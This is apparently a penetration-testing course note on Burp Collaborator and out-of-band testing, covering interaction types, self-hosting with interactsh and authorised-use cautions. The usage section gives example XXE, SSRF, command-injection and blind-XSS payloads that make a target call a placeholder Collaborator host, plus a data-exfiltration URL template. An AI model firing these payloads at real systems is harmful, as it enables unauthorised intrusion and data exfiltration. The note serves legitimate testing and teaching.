# Burp-Collaborator

Burp Collaborator is a network service that gives you an attacker-controlled DNS, HTTP and SMTP endpoint, so that vulnerabilities which produce no visible response can be proven by the connection the target makes back out to you.

> [!warning] Authorised use only
> Out-of-band payloads make a target's infrastructure connect to a host you control. That is a real, logged, outbound connection from the client's network, and on some networks it is itself a reportable security event. Confirm out-of-band testing is in scope before you send the first payload, and be prepared to explain the interactions in the client's egress logs. Never point a target at a third party's server, and never leave an OAST payload embedded in stored content after the engagement ends.

> [!important] Burp Suite is not installed on this machine
> `command -v burpsuite` returns nothing here, so Collaborator could not be exercised. Everything below is described from PortSwigger's published Collaborator documentation, cited under [References](#references); quoted strings are theirs. No UI label, menu path, or hotkey is asserted beyond what that documentation states. The self-hosted alternative in the last section *is* installable and its flags come from that project's own documentation.

---

## Overview

Most vulnerability detection is *in-band*: you send a payload and the answer comes back in the response — something reflected, an error, a changed status code, a measurable delay. A large and dangerous class of bugs produces none of those. PortSwigger's term for them is **"invisible vulnerabilities"** — those that don't trigger error messages, produce output differences, or cause time delays. The technique for finding them is **Out-of-band Application Security Testing (OAST)**, and Collaborator is PortSwigger's implementation.

The shift in perspective is the point. In-band testing asks *"what did the server say back to me?"* OAST asks *"what did the server go and do on my behalf?"* — and listens on a completely different channel for the answer.

### The interaction flow

PortSwigger documents it as two steps:

1. "Burp sends Collaborator payloads in a request to the target application. These are subdomains of the Collaborator server's domain."
2. When vulnerabilities exist, the target application may interact with the Collaborator server, and "Burp polls the server, to see whether interactions have occurred."

The critical detail is in the first step: **each payload is a unique subdomain**. Because the identifier sits in the hostname, the DNS lookup alone reaches the Collaborator server — the target need not complete an HTTP request, or even route to the internet at the IP layer, for you to learn the payload was processed. That property is why OAST works where nothing else does.

### What it detects that in-band testing cannot

| Vulnerability | Why the response is silent | What the interaction proves |
| --- | --- | --- |
| Blind XXE | The parser resolves the external entity but never echoes it | DNS + HTTP hit = external entity resolution; the exfiltrated data can be smuggled into the subdomain label or the URL path |
| Blind SSRF | The fetched response is discarded and the status code is constant | HTTP hit from the server's egress IP = the server fetched your URL, and the source IP tells you where from |
| Blind OS command injection | Output goes nowhere; the response is unchanged | DNS hit from `nslookup`/`curl` = command execution |
| Blind SQL injection with OOB support | No boolean or timing oracle survives | DNS hit from `UTL_HTTP`, `xp_dirtree`, `LOAD_FILE` on a UNC path, etc. |
| Stored / blind XSS | The payload fires in an admin panel you cannot see | HTTP hit carrying `document.cookie`, `location`, and `document.domain` |
| Insecure deserialisation | The gadget chain executes with no output path | DNS or HTTP hit = code execution inside the gadget |
| SSTI in a background job | Rendering happens asynchronously in a worker | Interaction = template evaluation |
| Server-side prototype pollution | Effects are internal to the process | Interaction from a polluted gadget = the pollution reached a sink |
| Email header injection | Mail is sent to a real user, not to you | SMTP interaction = the injected recipient was honoured |
| Log4Shell-style JNDI injection | The lookup happens deep in a logging call | LDAP/DNS interaction = the string reached a vulnerable lookup |

The pattern across all of these is the same: **you cannot see the effect, so you arrange for the effect to phone home.**

### DNS versus HTTP interactions

Distinguishing the two is the single most useful diagnostic skill in OAST work, because the *type* of interaction you receive tells you what the target is and is not able to do.

**A DNS interaction only.** The target resolved your hostname but no connection followed:

- The payload was definitely processed — something asked a resolver for your name, which alone confirms injection into a sink that takes a hostname or URL.
- Egress is filtered at the IP or TCP layer while DNS is allowed out, usually via an internal resolver that forwards recursively. This is extremely common in segmented enterprise networks and cloud VPCs.
- The source IP you see is the *recursive resolver's*, not the target's. Useful reconnaissance, but not the application's egress address.
- Exfiltration is still possible, but only through the hostname: data must be encoded into subdomain labels, capped at 63 characters per label and 255 for the whole name, with a constrained character set. This is the mechanism behind [[Lab-Exploiting-blind-XXE-to-exfiltrate-data-using-a-malicious-external-DTD]].

**A DNS interaction followed by an HTTP interaction.** The target resolved the name *and* completed a TCP connection:

- The application has genuine outbound HTTP egress, so the full range of SSRF follow-ups is available: [[SSRF-to-Cloud-Metadata]], internal port scanning, [[Protocol-Smuggling-via-SSRF]].
- The HTTP connection's source IP *is* the application's egress address (or its NAT gateway or proxy). Record it — often the strongest evidence in the report.
- The request carries more evidence: the `User-Agent` frequently identifies the fetching library (`Java/1.8.0`, `python-requests`, `curl`, `libwww-perl`, a headless browser), narrowing the vulnerability class immediately.
- Larger exfiltration becomes practical via the URL path, query string, or a POST body.

**An SMTP interaction.** Something delivered mail to the Collaborator's mail service — a mail-header or recipient injection, or a "notify this address" feature reaching an attacker-controlled destination.

**No interaction at all.** Genuinely ambiguous, and where most false negatives live: the sink may not exist, or a WAF blocked the payload, or DNS filtering blocked the domain, or the target has no egress, or the interaction fell outside your polling window. See [Troubleshooting](#troubleshooting).

---

## Installation

Collaborator is a service used by Burp Suite Professional and Burp Suite DAST; the client half is built into Burp and there is nothing to install for the default public server. Burp Suite Community Edition does not include it.

Nothing to verify locally, because Burp is not installed here:

```bash
command -v burpsuite burp
# (no output)
```

PortSwigger's public Collaborator servers are used by default. The documentation states: "Currently, the domains in use are `*.burpcollaborator.net` or `*.oastify.com`", and notes that Burp periodically rotates domain names to minimise WAF blocking issues. That rotation matters — a payload domain that a target's DNS filter blocked last year may work today, and a domain you hard-code into a script will eventually stop matching what Burp generates.

---

## Usage

### Generating and placing payloads

PortSwigger documents a payload-generation interface where you specify how many payloads you want, choose whether to **"Include Collaborator server location"** in them, and then **"Copy to clipboard"**.

The generated payload is a unique hostname. Where you put it depends on the sink:

```http
POST /api/v1/import HTTP/1.1
Host: target.example
Content-Type: application/xml

<?xml version="1.0"?>
<!DOCTYPE data [
  <!ENTITY xxe SYSTEM "http://UNIQUE-ID.oastify.com/xxe">
]>
<data>&xxe;</data>
```

```http
POST /api/v1/fetch HTTP/1.1
Host: target.example
Content-Type: application/json

{"url":"http://UNIQUE-ID.oastify.com/ssrf"}
```

```bash
# Blind OS command injection — several forms, because the shell and the
# available binaries vary. Substitute your own Collaborator subdomain.
; nslookup UNIQUE-ID.oastify.com
| curl http://UNIQUE-ID.oastify.com/cmd
`ping -c 1 UNIQUE-ID.oastify.com`
$(host UNIQUE-ID.oastify.com)
```

`nslookup`, `host` and `ping` are worth trying first: they need only DNS, so they succeed on targets that have no HTTP egress at all.

For [[Blind-XSS]] the payload has to survive storage and fire in a context you never see:

```html
<script src="//UNIQUE-ID.oastify.com/x.js"></script>
```

The `<script src>` form is preferable to an inline `fetch()` because the browser's own script load performs the DNS lookup and the HTTP request without needing the fetch to succeed, and because it is more likely to survive some sanitisers intact. Note that a dedicated blind-XSS service such as [[XSSHunter-Express-Setup]] does more than Collaborator here — it captures the DOM, the URL, and cookies, and correlates them per payload.

### Encoding data into the interaction

Once an interaction is confirmed, the next question is always *how much can I get out through it?*

**Through the DNS hostname.** Data must be chunked to fit the 63-character label and 255-character name limits, and must survive the DNS character set — Base32 or hex, not Base64 (which uses `+` and `/`). This is how a blind XXE with no HTTP egress still exfiltrates a file: the contents are read into a parameter entity, embedded in a hostname, and leaked one lookup at a time.

**Through the HTTP request.** Far more capacity — put the data in the path or query string:

```text
http://UNIQUE-ID.oastify.com/?d=BASE64DATA
```

The whole request line and headers arrive at the Collaborator server and are shown in the interaction detail.

### Polling and reading interactions

PortSwigger documents automatic polling of the Collaborator server at 60-second intervals, with a **"Poll now"** button for checking immediately rather than waiting for the automatic cycle. The results can be filtered by interaction type using **HTTP**, **DNS** and **SMTP** buttons.

Two consequences follow from the polling model:

- **An interaction is not instant.** Up to a minute can pass between the target's callback and it appearing in Burp. Do not conclude a payload failed because nothing appeared within ten seconds — poll manually.
- **Delayed interactions are meaningful.** An interaction that arrives twenty minutes after you sent the payload almost certainly came from a background job, a scheduled task, an administrator opening a ticket, or an email being processed. That timing *is* evidence about where the sink lives, and it is worth recording in the finding.

### Correlating payloads

Because each payload is a unique subdomain, you can send many at once and still know which one fired. Generate one payload per candidate parameter rather than one per request; keep a written mapping of payload subdomain → request, parameter and time sent; and when an interaction arrives, look the subdomain up rather than reasoning about which payload it "probably" was. Adding a distinguishing path to HTTP payloads (`/xxe`, `/ssrf-url-param`, `/cmd-injection-filename`) makes the interaction self-describing even if the notes are lost.

---

## Key features

| Feature | Why it matters |
| --- | --- |
| Unique subdomain per payload | Correlation. Many simultaneous payloads, unambiguous attribution. |
| DNS capture | Works where the target has no HTTP egress at all — the commonest real-world case in segmented networks. |
| HTTP capture | Full request visible: source IP, `User-Agent`, path, headers, body. |
| SMTP capture | Detects mail-header and recipient injection. |
| Source IP recording | Identifies the application's egress address, or its resolver's. |
| Interaction timing | Distinguishes synchronous sinks from background jobs and human-triggered stored payloads. |
| Automatic polling (60 s) plus "Poll now" | Unattended detection during long scans, with manual override. |
| Integration with Scanner | Active audits inject Collaborator payloads automatically. |
| Extension API | Extensions can create Collaborator clients and payloads — see [[Burp-Extension-Development]]. |
| Private server deployment | Keeps interaction data off a third-party host. |
| Domain rotation | Reduces the chance the payload domain is already on a blocklist. |

---

## Self-hosting and alternatives

Two reasons to stop using the public server. *Evidence handling*: interactions sent to `oastify.com` mean data derived from your client's systems transits a third party's infrastructure, which some contracts prohibit outright. *Blocklisting*: `burpcollaborator.net` and `oastify.com` are well-known strings, and mature defences filter them at the DNS layer or the WAF, producing false negatives that look exactly like "not vulnerable".

### Private Burp Collaborator server

PortSwigger documents deploying a private Collaborator server. From that documentation:

- Supported by **Burp Suite Professional** and **Burp Suite DAST**; no separate licence key is required.
- A dedicated domain is recommended. The DNS configuration requires "an A or AAAA record for the Collaborator subdomain that points to the external IP", "an NS record for the Collaborator subdomain that points to the Collaborator name server", and "an A or AAAA record for the Collaborator name server".
- Default listening ports: DNS on "UDP port 53", HTTP on "TCP port 80", HTTPS on "TCP port 443", SMTP on "TCP ports 25 and 587", and SMTPS on "TCP port 465". These are configurable.
- Configuration lives in a `collaborator.config` file specifying `serverDomain` and other settings.
- The documentation notes that the basic setup does not support "valid trusted HTTPS connections" — a properly issued certificate has to be configured separately if you need HTTPS callbacks to succeed against clients that validate.

The NS delegation is what people get wrong. Without it your host never sees the DNS queries — they are answered by whatever nameserver is authoritative for the parent zone — so DNS-only detection silently stops working while HTTP detection appears fine.

### interactsh

`interactsh` from ProjectDiscovery is an open-source, self-hostable OAST server and client, MIT licensed, and it is the standard alternative when Burp Professional is not available. It is the OAST backend that nuclei uses.

Per its documentation it supports DNS (IPv4 and IPv6), HTTP/HTTPS, SMTP/SMTPS and LDAP, with SMB, FTP/FTPS and a Responder integration available on self-hosted instances. Public servers listed by the project include `oast.pro`, `oast.live`, `oast.site`, `oast.online`, `oast.fun` and `oast.me`.

```bash
# Client
go install -v github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest

# Server (self-hosted)
go install -v github.com/projectdiscovery/interactsh/cmd/interactsh-server@latest
```

Documented client flags include `-s`/`-server` to select the server, `-n`/`-number` to generate multiple payloads, `-token` to authenticate to a protected server, and `-o` to write interactions to a file. Documented server flags include `-d`/`-domain`, `-sa`/`-skip-acme`, `-wildcard`, `-ldap`, and `-ftp`/`-smb`/`-responder` for the additional protocols.

Neither `interactsh-client` nor `interactsh-server` is installed on this machine.

For a single confirmation on an engagement where you already control a domain, a DNS-capable listener plus a webserver is enough — but you lose per-payload correlation, a durable searchable record, and SMTP, which is why it is a fallback rather than a workflow.

---

## Where it fits

Collaborator is not a discovery tool in its own right — it is the *proof channel* for techniques discovered elsewhere. It belongs at the point where an in-band test comes back inconclusive.

The decision looks like this:

```text
Payload sent
 ├─ Response changed?          → in-band confirmation, no OAST needed
 ├─ Response timing changed?   → time-based oracle
 └─ Nothing changed at all     → OAST: send a Collaborator payload
      ├─ DNS only              → sink confirmed, no HTTP egress
      ├─ DNS + HTTP            → sink confirmed, full egress; escalate
      ├─ SMTP                  → mail injection confirmed
      └─ Nothing               → inconclusive, not "not vulnerable"
```

Notes in this course that depend on this channel: [[XML-eXternal-entity(XXE)-Injection]] with [[Lab-Blind-XXE-with-out-of-band-interaction]], [[Lab-Blind-XXE-with-out-of-band-interaction-via-XML-parameter-entities]] and [[Lab-Exploiting-blind-XXE-to-exfiltrate-data-using-a-malicious-external-DTD]] (the blind XXE labs are unsolvable without an OAST endpoint); [[Blind-SSRF]] and [[Server-Side-Request-Forgery]], where the interaction *is* the finding, escalating through [[SSRF-to-Cloud-Metadata]] and [[Protocol-Smuggling-via-SSRF]]; [[Blind-OS-Command-Injection-Example]]; [[Out-of-Band-SQL-Injection-(OOB-SQLi)]] and [[Blind-SQL-Injection]] when no boolean or timing oracle survives; [[Blind-XSS]] with [[XSSHunter-Express-Setup]]; [[Serialization-and-Templating/Insecure-Deserialization/Insecure-Deserialization|Insecure Deserialization]] and [[JNDI-Injection-and-Log4Shell]]; [[Detecting-SSTI]]; [[Server-Side-Prototype-Pollution]]; and [[Web-Cache-Poisoning]] with [[Detecting-Request-Smuggling]] for confirming an injected header or smuggled request reached a back-end.

The sibling course `API-Security-and-Advanced-API-Exploitation` covers the API-protocol side of Burp in its own material; this note stays with the web-application angle.

---

## Security considerations

> [!caution] OAST payloads leave the engagement and outlive it
> A stored blind-XSS or blind-XXE payload sits in the client's database until someone removes it. Every time an administrator opens that record, the payload fires again — potentially months after the test closed, potentially into a Collaborator instance you no longer control, potentially into one that has been reassigned to someone else. Track every stored payload you plant and have them removed at the end of the engagement.

- **The public server is a third party.** Interaction data — including anything exfiltrated through it — reaches PortSwigger's infrastructure. If the contract restricts where client data may be processed, use a private Collaborator server or a self-hosted `interactsh` instance.
- **Exfiltrated content becomes evidence in transit.** Do not exfiltrate more than the finding needs. One file, one record, one hostname is a proof of concept; dumping a customer table is a data breach you caused.
- **Outbound callbacks generate real alerts.** Coordinate with the client's SOC, or expect to be part of an incident response you triggered.
- **Never point a payload at someone else's domain.** An OAST domain you do not control means the target's data went to an uncontrolled third party, and you cannot prove what happened.
- **A self-hosted OAST server is internet-exposed by definition.** It must accept DNS from anywhere and HTTP from anywhere. Harden it, keep it patched, put nothing else on the host, and shut it down when the engagement ends. It also becomes a record of your client's internal hostnames and egress addresses, so treat its logs as engagement evidence.
- **Domain reuse leaks between clients.** Reusing the same private Collaborator domain across engagements means a late-firing payload from client A arrives while you are testing client B. Rotate, or at minimum record which subdomains belong to which engagement.

---

## Troubleshooting

**No interaction at all — is the target not vulnerable?**
Not established. Rule out the alternatives in this order:

1. **Poll manually.** Automatic polling is on a 60-second cycle; the interaction may not have been fetched yet.
2. **Prove your listener works.** Resolve the payload hostname yourself from an unrelated network. If your own lookup does not appear, the problem is your Collaborator configuration, not the target.
3. **Try DNS-only payloads.** If HTTP fails but `nslookup` succeeds, the target has DNS egress and no HTTP egress — a finding in itself, and it changes the exploitation path.
4. **Assume the domain is blocked.** `burpcollaborator.net` and `oastify.com` are widely blocklisted; switch to a private server on a neutral domain, or `interactsh`.
5. **Consider a WAF.** Check whether a benign version of the same request gets a different response than the payload-bearing one.
6. **Wait longer.** Background jobs, mail queues and human-triggered stored payloads can take hours.

**A DNS interaction arrives but no HTTP interaction.**
Expected and informative: the target resolved the hostname but did not open a TCP connection — egress filtering, a proxy requirement, or a sink that only performs a lookup. Pivot to DNS-based exfiltration. Relatedly, the source IP of a DNS interaction is the recursive resolver's, not the application's; only an HTTP interaction reveals the application's egress address.

**Interactions arrive that you did not cause.**
Search engines and scanners probe OAST domains, producing background noise, and a payload planted earlier may be firing on a delay. Always match the subdomain against your payload log before attributing an interaction to the request you just sent.

**A private Collaborator server receives HTTP but never DNS.**
The NS delegation is missing or wrong. Confirm the NS record for the Collaborator subdomain points at the Collaborator nameserver, and that the nameserver's own A/AAAA record resolves. Verify from outside your own network.

**HTTPS callbacks fail against a private server.**
PortSwigger notes the basic setup does not support valid trusted HTTPS connections, so clients that validate certificates refuse. Configure a properly issued certificate, or use plain HTTP payloads where the client tolerates them.

**Payloads work in Repeater but the Scanner finds nothing.**
Scanner injects Collaborator payloads only into parameters and headers it identified. If the sink is in a parameter the crawler never saw, discover it first — `arjun` is installed here for that — and test it by hand in [[Burp-Repeater]].

---

## References

- PortSwigger — *Burp Collaborator* (overview, "invisible vulnerabilities", OAST, the interaction flow): <https://portswigger.net/burp/documentation/collaborator>
- PortSwigger — *Using Burp Collaborator* (payload generation, "Include Collaborator server location", "Copy to clipboard", polling, "Poll now", HTTP/DNS/SMTP filtering, the `*.burpcollaborator.net` and `*.oastify.com` domains): <https://portswigger.net/burp/documentation/desktop/tools/collaborator>
- PortSwigger — *Deploying a private Burp Collaborator server* (DNS records, default ports, `collaborator.config`): <https://portswigger.net/burp/documentation/collaborator/deploying>
- PortSwigger — *Out-of-band application security testing (OAST)*: <https://portswigger.net/burp/application-security-testing/oast>
- ProjectDiscovery — *interactsh* (protocols, public servers, client and server flags, MIT licence): <https://github.com/projectdiscovery/interactsh>
- IETF RFC 1035 — *Domain Names — Implementation and Specification* (the 63-octet label and 255-octet name limits that constrain DNS exfiltration): <https://www.rfc-editor.org/rfc/rfc1035>
- PortSwigger Web Security Academy — [*Blind SSRF*](https://portswigger.net/web-security/ssrf/blind) and [*Blind XXE*](https://portswigger.net/web-security/xxe/blind)

---

## Related

- [[Blind-SSRF]] — the canonical Collaborator use case; the interaction is the entire finding.
- [[Server-Side-Request-Forgery]] — the parent technique, and where the egress IP evidence goes.
- [[SSRF-to-Cloud-Metadata]] — escalation once a DNS-plus-HTTP interaction proves real egress.
- [[Protocol-Smuggling-via-SSRF]] — what becomes possible once outbound connections are confirmed.
- [[XML-eXternal-entity(XXE)-Injection]] — external entity resolution proven out of band.
- [[Lab-Blind-XXE-with-out-of-band-interaction]] — the lab that cannot be solved without an OAST endpoint.
- [[Lab-Exploiting-blind-XXE-to-exfiltrate-data-using-a-malicious-external-DTD]] — exfiltration encoded into DNS labels and URLs.
- [[Blind-OS-Command-Injection-Example]] — `nslookup` and `curl` payloads proving execution with no output channel.
- [[Out-of-Band-SQL-Injection-(OOB-SQLi)]] — database-side network functions as the callback mechanism.
- [[Blind-XSS]] — stored payloads firing in an administrative context you never see.
- [[XSSHunter-Express-Setup]] — a blind-XSS-specific alternative that captures DOM and cookies, not just the hit.
- [[JNDI-Injection-and-Log4Shell]] — LDAP and DNS callbacks from a logging sink.
- [[Burp-Repeater]] — where OAST payloads are placed by hand and iterated.
- nuclei — uses `interactsh` as its OAST backend for the same detection class.
